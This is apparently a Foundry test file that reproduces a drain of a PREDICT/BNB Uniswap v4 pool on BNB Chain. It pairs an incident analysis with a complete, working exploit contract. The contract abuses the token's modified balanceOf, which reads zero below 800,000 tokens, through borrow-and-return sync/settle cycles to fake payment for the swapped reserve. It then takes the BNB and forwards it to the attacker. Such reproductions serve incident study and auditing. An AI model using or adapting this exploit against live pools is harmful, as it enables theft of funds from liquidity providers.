// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {IERC20} from "forge-std/interfaces/IERC20.sol";

// PREDICT trojaned-balanceOf v4 difference-settlement drain PoC (BNB Chain, 2026-12-10). Offline suite.
//
// Reproduces the realized loss end to end on a localhost anvil fork warmed from the archive. Every
// protocol call is a typed call on the real verified BSC contracts in the snapshot: the Uniswap v4
// PoolManager and the PREDICT token. No vm.store, no vm.mock, no vm.prank of the token or the manager,
// no deal() of PREDICT. The 800,000-PREDICT balanceOf cliff comes entirely from PREDICT's own deployed
// code. The only cheat is vm.expectRevert in the negative control.
//
// @KeyInfo - Total Lost : 14.599298967413452269 BNB (PREDICT/BNB pool outflow kept by the attacker on the
//                         single constructor tx; 1,245 later copycat swaps are out of scope)
// Attacker EOA        : https://bscscan.com/address/0xc21b379091235b748d90291099fae3994479bb8c
// Attack Contract     : 0xf1BfA3691476a6e7872E1125C620b4dd25123991 (self-deploying, zero-value ctor tx)
// Vulnerable Contract : PREDICT token https://bscscan.com/address/0xfab8d3b7830aceec3475cdab5d5fd7a482d52c57#code
// Via                 : Uniswap v4 PoolManager https://bscscan.com/address/0x28e2ea090877bf75740558f6bfb36a5ffee9e9df
// Attack Tx           : https://bscscan.com/tx/0xd9e4401f1e39b5c894fcc38ac53be8cd51458fb603df57e2b4a132712b01ab82
//
// @Analysis
// PREDICT imports a file named "@openzeppelin/contracts@5.7.0/token/ERC20/ERC20.sol" that is NOT the real
// OpenZeppelin ERC20. Its only modification is the balanceOf *view*:
//
//     function balanceOf(address account) public view virtual returns (uint256) {
//         if (_balances[account] >= 800000 * 10**18) { return _balances[account]; }
//         else { return 0; }
//     }
//
// transfer / _update / _balances are a normal ERC20 (real balances move correctly); only the view lies,
// returning 0 whenever the real balance is below 800,000 PREDICT.
//
// Uniswap v4 settles ERC20 payments by DIFFERENCE. Inside an unlock the payer calls sync(currency), which
// snapshots currency.balanceOf(PoolManager), then transfers tokens in, then calls settle(), and the manager
// credits balanceOf(now) - snapshot. For PREDICT this reader is the trojaned balanceOf above, so both the
// snapshot and the post-transfer reading cross the 800,000 cliff. At the fork block the PREDICT/BNB pool
// (currency0 = native BNB, currency1 = PREDICT, fee 75, tickSpacing 1, no hook) holds 1,151,981.02 PREDICT in
// the PoolManager, above the cliff, so it reads truthfully.
//
// Attack (inside one unlock):
//  1. swap: sell the entire 1,151,981.02 PREDICT reserve for 14.599298967413452269 native BNB, opening a
//     PREDICT debt equal to the amount sold and a positive BNB credit.
//  2. Cover the PREDICT debt with two sync/settle cycles, each borrowing PREDICT from the PoolManager with
//     take() (dropping its real balance just below 800,000 so balanceOf reads 0), snapshotting 0 with sync(),
//     returning the borrowed PREDICT with transfer() (manager back above the cliff), then settle() credits
//     balanceOf(now) - 0 = the manager's whole real balance against a near-zero net deposit. The two credits
//     sum to exactly the swap debt, so the PREDICT delta closes at zero while the manager's real PREDICT
//     balance is left untouched (borrow-and-return).
//  3. take(native BNB, 14.599298967413452269) to zero the BNB credit and keep the coins.
//
// The threshold-crossing PREDICT is a flash borrow from the PoolManager itself (take/swap/settle are all
// permissionless inside unlock), not a privileged holding; no PREDICT is minted to the attacker.

address constant ATTACKER = 0xC21B379091235B748D90291099fae3994479BB8c;
address constant PREDICT = 0xfAb8d3b7830ACEEC3475cdaB5d5Fd7A482d52C57;
address constant POOL_MANAGER = 0x28e2Ea090877bF75740558f6BFB36A5ffeE9e9dF;
address constant NATIVE_BNB = address(0); // currency0 of the pool

uint24 constant POOL_FEE = 75;
int24 constant POOL_TICK_SPACING = 1;
uint256 constant THRESHOLD = 800_000 ether; // PREDICT balanceOf cliff

// Uniswap v4 rejects price limits equal to TickMath's bounds, so use bound - 1.
uint160 constant V4_MAX_USABLE_SQRT_PRICE = 1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_341;

struct PoolKey {
    address currency0;
    address currency1;
    uint24 fee;
    int24 tickSpacing;
    address hooks;
}

struct SwapParams {
    bool zeroForOne;
    int256 amountSpecified;
    uint160 sqrtPriceLimitX96;
}

interface IUniswapV4PoolManager {
    function unlock(bytes calldata data) external returns (bytes memory);
    function swap(PoolKey memory key, SwapParams memory params, bytes calldata hookData) external returns (int256);
    function settle() external payable returns (uint256);
    function sync(address currency) external;
    function take(address currency, address to, uint256 amount) external;
}

contract PREDICT_exp is Test {
    uint256 internal constant ATTACK_BLOCK = 138_432_319;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", ATTACK_BLOCK - 1);
        vm.label(ATTACKER, "Attacker / Profit Receiver");
        vm.label(PREDICT, "PREDICT (trojaned balanceOf)");
        vm.label(POOL_MANAGER, "Uniswap V4 PoolManager");
    }

    function testExploit() public {
        // Sanity: nothing is pre-funded with PREDICT. The crossing capital is sourced on-fork.
        assertEq(IERC20(PREDICT).balanceOf(ATTACKER), 0, "attacker EOA pre-held PREDICT");

        PredictExploit exploit = new PredictExploit();
        assertEq(IERC20(PREDICT).balanceOf(address(exploit)), 0, "attack contract pre-held PREDICT");

        uint256 mgrPredictBefore = IERC20(PREDICT).balanceOf(POOL_MANAGER);
        uint256 attackerBnbBefore = ATTACKER.balance;
        emit log_named_decimal_uint("pool manager PREDICT reserve", mgrPredictBefore, 18);

        exploit.attack();

        uint256 mgrPredictAfter = IERC20(PREDICT).balanceOf(POOL_MANAGER);
        // The manager's real PREDICT balance is left exactly as it was (borrow-and-return).
        assertEq(mgrPredictAfter, mgrPredictBefore, "manager PREDICT not restored");
        // No PREDICT stuck in the attack contract.
        assertEq(IERC20(PREDICT).balanceOf(address(exploit)), 0, "PREDICT stuck in attack contract");

        uint256 profit = ATTACKER.balance - attackerBnbBefore;
        emit log_named_decimal_uint("attacker BNB profit", profit, 18);

        // On-chain the pool paid out 14.599298967413452269 BNB on the single constructor tx.
        assertGe(profit, 14.5 ether, "BNB gain below expected");
        assertApproxEqAbs(profit, 14.599_298_967_413_452_269 ether, 0.01 ether, "BNB gain != on-chain figure");
    }

    // Negative control: the SAME entry (open the unlock, sell the whole PREDICT reserve for BNB, take the BNB)
    // but WITHOUT the cliff-crossing phantom-credit step that fakes the PREDICT payment. With PREDICT's balance
    // kept above the 800,000 cliff, v4's difference settlement credits only what is actually delivered, so the
    // swap's PREDICT debt is never covered and the whole unlock reverts with CurrencyNotSettled. This isolates
    // the trojaned balanceOf cliff as the sole source of the attacker's gain: no cliff cross, nothing stolen.
    function testControl_HonestSettleReverts() public {
        PredictExploit ctrl = new PredictExploit();
        ctrl.setControlMode(true);
        uint256 attackerBnbBefore = ATTACKER.balance;
        vm.expectRevert(); // CurrencyNotSettled: the PREDICT debt cannot be covered without the cliff cross
        ctrl.attack();
        assertEq(ATTACKER.balance, attackerBnbBefore, "control must not profit");
    }
}

contract PredictExploit {
    IUniswapV4PoolManager private constant MANAGER = IUniswapV4PoolManager(POOL_MANAGER);

    PoolKey private poolKey =
        PoolKey({currency0: NATIVE_BNB, currency1: PREDICT, fee: POOL_FEE, tickSpacing: POOL_TICK_SPACING, hooks: address(0)});

    bool public controlMode;

    function setControlMode(bool v) external {
        controlMode = v;
    }

    function attack() external {
        MANAGER.unlock("");
    }

    function unlockCallback(bytes calldata) external returns (bytes memory) {
        require(msg.sender == POOL_MANAGER, "only PoolManager");

        // The pool's whole PREDICT reserve, read truthfully because it is above the cliff.
        uint256 reserve = IERC20(PREDICT).balanceOf(POOL_MANAGER);

        // 1. Sell the entire PREDICT reserve for native BNB (exact input, currency1 -> currency0).
        int256 packed = MANAGER.swap(
            poolKey,
            SwapParams({zeroForOne: false, amountSpecified: -int256(reserve), sqrtPriceLimitX96: V4_MAX_USABLE_SQRT_PRICE}),
            ""
        );
        int128 deltaBnb = int128(packed >> 128); // currency0 (native BNB) delta, positive = owed to us
        int128 deltaPredict = int128(packed); // currency1 (PREDICT) delta, negative = we owe
        uint256 bnbOut = uint256(uint128(deltaBnb));
        uint256 debt = uint256(uint128(-deltaPredict)); // PREDICT we owe == reserve

        if (controlMode) {
            // Honest path: take the BNB WITHOUT the cliff-crossing phantom credit. The PREDICT debt is never
            // covered, so v4 reverts at unlock end (CurrencyNotSettled). Nothing is stolen.
            MANAGER.take(NATIVE_BNB, address(this), bnbOut);
            return "";
        }

        // 2. Cover the PREDICT debt with two phantom-credit cycles, borrowing from the manager itself.
        //    Each settle credits the manager's full real balance (snapshot was 0 below the cliff).
        //    Pick borrow sizes so the two credits sum to exactly `debt`.
        uint256 q1 = reserve - (THRESHOLD - 1); // drop manager to threshold-1 (balanceOf -> 0)
        uint256 net1 = reserve - q1;
        uint256 net2 = debt - net1;
        uint256 q2 = reserve - net2;

        _phantomCredit(q1);
        _phantomCredit(q2);
        // deltaPredict now nets to zero: -debt + net1 + net2 == 0.

        // 3. Take the native BNB out, zeroing the BNB credit.
        MANAGER.take(NATIVE_BNB, address(this), bnbOut);

        // Forward the proceeds to the attacker EOA.
        (bool ok,) = ATTACKER.call{value: address(this).balance}("");
        require(ok, "forward failed");
        return "";
    }

    // Borrow `amount` PREDICT from the manager (dropping its real balance below the cliff so balanceOf reads
    // 0), snapshot, return the full `amount`, then settle. The manager credits balanceOf(now) - 0, i.e. its
    // entire real balance, while our net PREDICT outflow for the cycle is zero.
    function _phantomCredit(uint256 amount) internal {
        MANAGER.take(PREDICT, address(this), amount); // real balance moves; balanceOf(manager) -> 0
        MANAGER.sync(PREDICT); // snapshot 0
        IERC20(PREDICT).transfer(POOL_MANAGER, amount); // return it; manager back above the cliff
        MANAGER.settle(); // credit = full balanceOf - 0
    }

    receive() external payable {}
}
